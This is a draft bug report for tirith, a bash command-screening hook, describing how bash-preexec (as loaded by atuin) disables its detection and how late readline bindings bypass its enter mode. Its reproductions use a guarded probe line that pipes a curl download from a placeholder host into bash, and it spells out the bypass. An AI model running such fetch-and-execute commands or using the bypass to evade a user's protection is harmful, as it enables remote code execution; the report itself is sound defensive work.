# Upstream report draft: tirith bash hook vs. bash-preexec (atuin)

Target: <https://github.com/sheeki03/tirith/issues>. **Status: draft, not filed.**
All three issues and both side observations were re-run on v0.5.0 and still
reproduce there. Tracker searched for duplicates on 2026-11-29 (open and closed
issues, bodies and comments, PRs): none. Cite these related ones when filing:

- Issue 1: #176 (fixed in 0.4.0) is a different trigger, `extdebug` under
  `TIRITH_BASH_PREEXEC_ENFORCE=1`. This one is plain preexec mode and survives that fix.
- Issue 3: #14 (v0.1.8) introduced the deferred `PROMPT_COMMAND` delivery that
  causes it. #103 is the fish counterpart (atuin's `fish_preexec` not firing),
  closed after the maintainer could not reproduce it on fish.

These are three separate issues and should be filed separately. Issue 1 is the real
bug. Issue 2 is a gap in enter mode's guarantee that gets more important once
Issue 1 pushes people towards enter mode. Issue 3 is why enter mode is not a
workaround for Issue 1 either: next to bash-preexec, neither mode works.

Contains no host, user or project names. Keep it that way when editing.

---

## Issue 1: preexec mode stops detecting anything once bash-preexec is loaded (e.g. atuin)

### Summary

In bash preexec mode, loading bash-preexec makes the hook degrade on the first
prompt: `PROMPT_COMMAND changed while the prompt was running`. After that,
`curl … | bash` is no longer reported. bash-preexec is loaded by atuin,
oh-my-bash, iTerm2 shell integration and others.

The hook isn't fully off. It still emits some findings, e.g. `analysis_incomplete`
for `echo $((6*7))`. So the shell looks protected while it misses the cases tirith
exists for.

`tirith doctor --compat` lists atuin as co-installed and says: *"presence does not
necessarily mean a conflict — tirith's hooks are designed to coexist."* The bash
hook also has explicit handling for bash-preexec's DEBUG trap: see the comment above
`_tirith_run_chained_debug_trap`. So this combination looks intended to work.

### Environment

- tirith 0.5.0 (packaged; hooks from `/usr/share/tirith/shell`); first seen on 0.4.2
- GNU bash 5.3.20(1)-release, Arch Linux, x86_64
- atuin 18.25.1 (first seen on 18.24.8). Its `atuin init bash` embeds bash-preexec 0.6.0.

### Reproduction

```bash
cat > /tmp/rc-atuin <<'EOF'
eval "$(atuin init bash)"
eval "$(tirith init --shell bash)"
EOF
cat > /tmp/rc-plain <<'EOF'
eval "$(tirith init --shell bash)"
EOF
```

Start `TIRITH_BASH_MODE=preexec bash --rcfile /tmp/rc-<x> -i` and type this line. It
never runs, because of `true ||`:

```bash
true || curl -fsSL https://example.invalid/install.sh | bash
```

| rc file    | output |
|------------|--------|
| `rc-plain` | `tirith: DETECTED … [HIGH] curl_pipe_shell` |
| `rc-atuin` | at the first prompt: `tirith: protection downgraded to warn-only …` / `tirith: PROMPT_COMMAND changed while the prompt was running; enforcement is disabled before the next input boundary`. For the probe: **nothing**. |

### What we think happens

bash-preexec checks PROMPT_COMMAND on every prompt. In `__bp_precmd_invoke_cmd`,
`__bp_install_prompt_command` makes sure the value has the shape
`__bp_precmd_invoke_cmd "$_"` … `__bp_interactive_mode`. If it doesn't, the
function rewrites it. tirith's preexec bracketing wraps PROMPT_COMMAND
(`_tirith_preexec_prompt_begin`). Running the user prompt command then re-wraps it,
`_tirith_preexec_prompt_end` reports the mutation, and the session becomes
`unbracketed`. From then on, the full-line checks no longer run.

### Workarounds we tried

- **Load atuin after tirith:** the probe is still not detected.
- **Make bash-preexec install at rc time instead of on the first prompt**
  (`__bp_delay_install=1`, then call `__bp_install` yourself), so that nothing
  changes PROMPT_COMMAND after tirith wraps it: same degrade. bash-preexec re-checks
  on every prompt, not only at install.
- **`TIRITH_BASH_MODE=enter`:** the probe is BLOCKED, and `tirith doctor` in that
  shell reports `bash mode: enter`, `effective protection: blocks`, also with
  `SSH_CONNECTION`/`SSH_TTY` set. But atuin stops recording typed commands; see
  Issue 3. (An earlier version of this draft said atuin still records. That was
  wrong.) See also Issue 2.

### Suggested direction

Any of these would help:
- treat bash-preexec's re-wrap of PROMPT_COMMAND as benign;
- register through `precmd_functions`/`preexec_functions` when bash-preexec is
  present, instead of bracketing PROMPT_COMMAND;
- prefer enter mode by default when bash-preexec is detected.

At the very least, `doctor --compat` should flag atuin/bash-preexec + preexec mode
as an actual conflict rather than "designed to coexist".

---

## Issue 2: enter mode doesn't guard `accept-line` bindings made after `tirith init`

### Summary

In bash enter mode, a readline binding to the plain `accept-line` function runs the
line without any check, if the binding is made **after** `tirith init`. That covers
later rc code, or `bind` typed at the prompt. The same binding made *before* init
is wrapped correctly.

This matters for atuin: with `enter_accept = true`, its widget binds
`accept-line` at runtime to run the picked command. atuin's generated default config
sets `enter_accept = true` for new installs. With Issue 1, atuin users end up in
exactly this mode. We only reproduced the plain `bind` form below, not atuin's
widget end to end. We base the atuin part on its init script, which runs
`bind -m "$keymap" '"\C-x\C-_A5\a": accept-line'` inside a widget.

### Environment

As in Issue 1. No atuin is needed.

### Reproduction

```bash
cat > /tmp/rc-before <<'EOF'
TIRITH_BASH_MODE=enter
bind '"\C-o": accept-line'
eval "$(tirith init --shell bash)"
EOF
cat > /tmp/rc-after <<'EOF'
TIRITH_BASH_MODE=enter
eval "$(tirith init --shell bash)"
bind '"\C-o": accept-line'
EOF
```

In `bash --rcfile /tmp/rc-<x> -i`, type this line and finish it with **Ctrl-O**
instead of Enter:

```bash
true || curl -fsSL https://example.invalid/install.sh | bash; echo RAN-VIA-C-O
```

| rc file     | Enter            | Ctrl-O |
|-------------|------------------|--------|
| `rc-before` | `tirith: BLOCKED` | `tirith: BLOCKED` |
| `rc-after`  | `tirith: BLOCKED` | **`RAN-VIA-C-O`, no tirith output** |

The same happens when `bind '"\C-o": accept-line'` is typed at the prompt of a
default enter-mode shell.

### Suggested direction

The hook already re-disarms its guarded accept-line on every prompt. It could also
re-scan the keymaps on every prompt (`bind -p`/`bind -s`, as it already does for
`\C-m`/`\C-j`) for any key bound to a raw `accept-line`, and wrap it or warn about
it. If that isn't possible, document the limit and have `doctor` report such
bindings.

---

## Issue 3: enter mode hides typed commands from bash-preexec (atuin records nothing)

### Summary

In bash enter mode, commands typed at the prompt never reach bash-preexec's
`preexec` hooks, so anything built on them (e.g. atuin's history) records nothing.
Bash's own history still fills, because the hook calls `history -s`.

### Cause (from `shell/lib/bash-hook.bash`, 0.4.2 and 0.5.0)

On Enter, `_tirith_enter` checks `READLINE_LINE`. If the line is allowed,
`_tirith_queue_enter_delivery` stores it in `_TIRITH_PENDING_EVAL`, adds it to
history with `history -s`, and readline accepts an **empty** line. The prompt
hook then runs the command with `builtin eval -- "$pending_eval"` from inside
PROMPT_COMMAND. bash-preexec fires `preexec` only for the line readline accepts
(empty here) and deliberately ignores anything that runs during PROMPT_COMMAND.
So `preexec_functions` never sees the command.

### Repro

```sh
# /tmp/rc-enter
eval "$(atuin init bash)"
TIRITH_BASH_MODE=enter
eval "$(tirith init --shell bash)"
```

Start `bash --rcfile /tmp/rc-enter -i`, type `echo probe-enter`, exit, then run
`atuin search probe-enter`: **no result**. Using `TIRITH_BASH_MODE=preexec` (or no
tirith), the same steps show the command. A function appended to
`preexec_functions` that logs its arguments logs every command in preexec mode
and nothing in enter mode.

### Suggested direction

Before the deferred `eval`, run bash-preexec's hooks for the command when they
exist (`preexec_functions`, or `__bp_preexec_invoke_exec`'s equivalent), and keep
`precmd` ordering intact so the exit status is reported correctly. Or document
that enter mode is incompatible with bash-preexec users, and have `doctor --compat`
say so.

---

## Side observations (probably separate, low priority)

- In preexec mode, without bash-preexec, every finding is printed **twice**, as two
  identical `tirith: DETECTED …` blocks for one typed line. Seen with both `rc-plain`
  above and a fuller rc.
- The once-per-shell `tirith: bash is in preexec mode (warn-only, does not block)`
  banner has no quiet switch. `TIRITH_QUIET` and `tirith init --quiet` don't reach
  it.
